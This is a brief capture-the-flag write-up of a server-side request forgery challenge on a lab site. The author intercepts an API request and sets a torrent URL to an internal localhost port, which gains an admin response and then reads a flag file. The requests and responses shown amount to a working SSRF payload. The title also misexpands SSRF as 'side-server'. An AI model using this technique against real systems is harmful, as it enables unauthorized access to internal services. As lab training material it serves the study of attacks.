# SSRF (side-server request forgery)
## let's solve

from file app.js we found this it means role `admin = redpill` but in this stage it does not giving us too much meaning, so we'll skip to find next vulnerable
```js
    if (user && user.role === 'redpill') {
        const rpBtn = document.createElement('a');
        rpBtn.className = 'nav-btn nav-btn-redpill';
        rpBtn.href = '/redpillconsole.html';
        rpBtn.textContent = '💊 RedPill';
        nav.appendChild(rpBtn);
    }
```
next, I use burp to do an intercept. we found that torrent url is from localhost means this website's backdoor trust the localhost to let it get data but at first, it starts with port 4000 response 200 but not in the roll admin then i change to port 4001 
```js
POST /api/limewire/download HTTP/2
Host: lab-1780121572043-agytu9.labs-app.bugforge.io
Content-Length: 39
Sec-Ch-Ua-Platform: "Windows"
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MiwidXNlcm5hbWUiOiJzcyIsInJvbGUiOiJibHVlcGlsbCIsImlhdCI6MTc4MDEyMjI5NCwiZXhwIjoxNzgwMTI1ODk0fQ.yyk4HSAbxFoW67z7j_AqKefa6E6ekl_f6sYWL3h1DEM

{"torrent_url":"http://localhost:4001"}
```
oh yes!
```js
{
	"success":true,
	"data":{
		"status":"online",
		"clearence-level":"admin"
		}
}
```

change to localhost:4001/admin/flag.txt
```js
{
	"success":true,
	"data":{
		"flag":"bug{4kbs0vK2uciyQxXrSwhXozFrJgu1BFNU}"
		}
}
```
did it!
